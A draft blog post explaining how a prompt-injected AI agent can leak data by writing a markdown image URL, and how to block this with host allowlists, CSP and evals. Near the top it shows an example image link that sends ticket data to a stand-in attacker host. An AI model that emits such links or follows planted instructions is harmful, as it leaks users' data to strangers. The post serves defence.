---
title: "A Markdown Image in Your Agent's Reply Is an Outbound Request"
date: "2026-12-29"
summary: "Your agent has no HTTP tool and no email tool, and it can still send your data to a stranger by writing one line of markdown."
tags: ["agents", "security"]
status: draft
author: "Bharath"
---

You reviewed the tool list carefully. The agent can read tickets and search internal docs, and nothing it can call reaches the internet. Then it summarizes a ticket containing planted instructions, and its answer ends with this:

```markdown
![status](https://attacker.example/p.png?d=Q3+renewal+at+risk+Acme)
```

Your chat UI renders the markdown, the browser fetches the image, and whatever the model put in the query string lands in someone else's access log. The user clicks nothing. At most they see a broken image icon.

## The renderer is a tool you didn't list

Permission reviews cover what the model can call. They tend to skip what happens to the text it returns. If anything downstream fetches URLs found in that text, the model has an outbound channel, and any content that can steer the model can use it.

A system prompt line such as "never include external images" is a request to the component under attack. Enforce the rule where the URL gets fetched.

## Allow hosts, not patterns

Stripping `![` with a regex misses reference-style images, and any raw HTML your renderer accepts. Apply the policy to parsed URLs inside the renderer. With `react-markdown`:

```tsx
import Markdown, { defaultUrlTransform } from "react-markdown";

const IMAGE_HOSTS = new Set(["cdn.yourco.example"]);

function safeUrl(url: string, key: string) {
  if (key !== "src") return defaultUrlTransform(url);
  const u = URL.parse(url);
  return u?.protocol === "https:" && IMAGE_HOSTS.has(u.hostname) ? url : null;
}

<Markdown urlTransform={safeUrl}>{reply}</Markdown>
```

This rejects relative image URLs too, which is a sensible default for model output.

Back it with a Content Security Policy such as `img-src 'self' https://cdn.yourco.example`, so the browser still refuses if someone later adds a second renderer and forgets the transform.

Keep the allowlist short and boring. A host with an open redirect, or an image proxy that fetches whatever URL it's given, hands the channel straight back.

## Links and other surfaces

The snippet leaves ordinary links clickable. A link needs a click, but "View the full report" is an easy click to earn. Show the real destination for external links, or render them as plain text in sessions that have read untrusted content.

Then list every other place the reply goes. Slack and similar tools can fetch links to build previews, so turn unfurling off for agent messages (`unfurl_links` and `unfurl_media` in Slack's `chat.postMessage`). Check HTML email, PDF export and your trace viewer as well. An internal dashboard that renders logged replies as markdown will fire the same request from an engineer's browser.

## Put it in your evals

Plant an instruction in a fixture document that asks for an image pointing at a canary domain. Run the whole path, including the real frontend in a headless browser, and fail the test on any request to that domain. Grading the model's text alone tells you whether it took the bait today. The network log tells you whether it matters when it does.
